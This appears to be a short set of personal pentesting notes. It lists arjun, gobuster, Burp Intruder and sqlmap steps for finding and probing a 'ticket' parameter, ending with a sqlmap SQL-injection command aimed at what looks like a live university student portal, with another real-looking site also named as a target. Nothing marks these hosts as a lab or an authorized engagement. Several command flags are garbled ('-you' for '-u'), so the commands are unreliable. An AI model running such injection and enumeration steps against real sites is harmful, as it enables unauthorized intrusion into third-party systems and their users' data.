# sqlmap get parameters method

1. pipx install arjun
2. pipx ensurepath

gobuster dir -you http://154.57.164.77:32563/ -w /usr/share/wordlists/dirb/common.txt -x php
**usage:** arjun -you https://usosweb.tu.kielce.pl/kontroler.php?_action=dla_stud/index
**post usage:** arjun -you "https://rugcheck.xyz/" -m post
+param miner

GET /kontroler.php?_action=dla_stud/index&ticket=1

**Listen carefully m*:**
you get something like *ticket* as a parameter you then use burp suite repeater to take this request and put in a txt file for sqlmap and add *ticket* in txt for it to play with it *(note to take all the request from the repeater with cookies etc)*   *(ex txt: index?ticket=1* HTTP/1.1)

***burp Success:*** GET /kontroler.php?_action=dla_stud/index&ticket=1  (gave internal 500)
And:  GET /kontroler.php?_action=dla_stud/index&ticket=0 (gave 200 ok)

**Burp Intruder is your friend here.**

1. Send the request to **Intruder** .

2. Highlight the`0` in `ticket=0`.

3. Set payload type to **Numbers** .

4. Range: `1`to `100`(or `1000`).

5. **Start Attack.**

6. **Analyze:** Sort the results by "Status" or "Length." Look for any 200 OKs that have a _different_ response length than the `ticket=0`response.

```bash
sqlmap -u "https://usosweb.tu.kielce.pl/kontroler.php?_action=dla_stud/index" --data "ticket=0"
```
